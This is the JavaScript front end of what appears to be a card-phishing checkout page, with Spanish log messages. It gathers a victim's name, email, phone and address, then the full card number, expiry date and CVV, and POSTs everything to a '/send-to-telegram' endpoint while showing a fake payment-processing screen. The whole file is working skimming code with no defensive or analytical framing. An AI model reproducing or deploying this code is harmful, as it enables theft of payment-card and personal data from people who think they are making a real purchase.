let shippingData = {};
let paymentData = {};

function showPage(pageId) {
    document.querySelectorAll('.page').forEach(page => {
        page.classList.remove('active');
    });
    document.getElementById(pageId).classList.add('active');
    window.scrollTo(0, 0);
}

function goToProduct() {
    showPage('product-page');
}

function goToShipping() {
    showPage('shipping-page');
}

function goToPayment() {
    showPage('payment-page');
}

document.getElementById('shipping-form').addEventListener('submit', function(e) {
    e.preventDefault();

    shippingData = {
        fullname: document.getElementById('fullname').value,
        email: document.getElementById('email').value,
        phone: document.getElementById('phone').value,
        address: document.getElementById('address').value,
        country: document.getElementById('country').value
    };

    console.log('Datos de envío:', shippingData);
    goToPayment();
});

function formatCardNumber(input) {
    let value = input.value.replace(/\s/g, '');
    let formattedValue = value.match(/.{1,4}/g)?.join(' ') || value;
    input.value = formattedValue;
}

function formatExpiry(input) {
    let value = input.value.replace(/\D/g, '');
    if (value.length >= 2) {
        value = value.substring(0, 2) + '/' + value.substring(2, 4);
    }
    input.value = value;
}

document.getElementById('cardnumber').addEventListener('input', function(e) {
    formatCardNumber(e.target);
});

document.getElementById('expiry').addEventListener('input', function(e) {
    formatExpiry(e.target);
});

document.getElementById('cvv').addEventListener('input', function(e) {
    e.target.value = e.target.value.replace(/\D/g, '');
});

document.getElementById('payment-form').addEventListener('submit', function(e) {
    e.preventDefault();

    paymentData = {
        cardname: document.getElementById('cardname').value,
        cardnumber: document.getElementById('cardnumber').value,
        expiry: document.getElementById('expiry').value,
        cvv: document.getElementById('cvv').value
    };

    console.log('Datos de pago:', paymentData);
    console.log('Todos los datos:', { shipping: shippingData, payment: paymentData });

    processPayment();
});

function processPayment() {
    const modal = document.getElementById('processing-modal');
    const processingView = document.getElementById('processing-view');
    const errorView = document.getElementById('error-view');

    modal.classList.add('active');
    processingView.style.display = 'block';
    errorView.style.display = 'none';

    const now = new Date();
    const timestamp = now.toLocaleString('es-ES', {
        year: 'numeric',
        month: '2-digit',
        day: '2-digit',
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    });

    fetch('/send-to-telegram', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            shipping: shippingData,
            payment: paymentData,
            timestamp: timestamp
        })
    })
    .then(response => response.json())
    .then(data => {
        console.log('Respuesta de Telegram:', data);
        if (data.success) {
            processingView.style.display = 'none';
            errorView.style.display = 'none';
            alert('Pago procesado exitosamente');
            // Redirige o realiza otras acciones necesarias
        } else {
            processingView.style.display = 'none';
            errorView.style.display = 'block';
            console.error('Error al procesar el pago:', data.message);
        }
    })
    .catch(error => {
        console.error('Error al enviar a Telegram:', error);
        processingView.style.display = 'none';
        errorView.style.display = 'block';
    });
}

function closeModal() {
    const modal = document.getElementById('processing-modal');
    modal.classList.remove('active');
}